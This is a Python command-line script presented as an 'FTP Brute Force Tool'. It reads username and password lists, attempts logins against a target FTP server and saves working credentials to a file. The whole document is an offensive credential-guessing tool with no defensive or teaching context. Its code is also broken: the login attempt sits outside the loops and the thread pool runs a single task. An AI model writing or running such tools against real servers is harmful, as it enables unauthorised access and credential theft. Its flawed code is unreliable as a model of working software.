from ftplib import FTP
from concurrent.futures import ThreadPoolExecutor, as_completed
import argparse
def ftp_brutfors(host,user_list,password_list):
    with open(user_list) as user_file:
        for user in user_file:
            user = user.strip()
            with open(password_list) as password_file:
                for password in password_file:
                    password = password.strip()
                    ftp = FTP(host)
    try:
        ftp.login(user, password)
        print(f"Success: {user}:{password}")
        with open("result.text", "a") as result_file:
            result_file.write(f"{user}:{password}\n")
    except Exception as e:
        print(f"Failed: not find pass and user - {e}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="FTP Brute Force Tool")
    parser.add_argument("host", help="Target FTP server")
    parser.add_argument("user_list", help="File containing list of usernames")
    parser.add_argument("password_list", help="File containing list of passwords")
    args = parser.parse_args()
    with ThreadPoolExecutor(max_workers=300) as executor:
        futures = {executor.submit(ftp_brutfors, args.host, args.user_list, args.password_list): None}
        for future in as_completed(futures):
            p = futures[future]
            banner = future.result()
            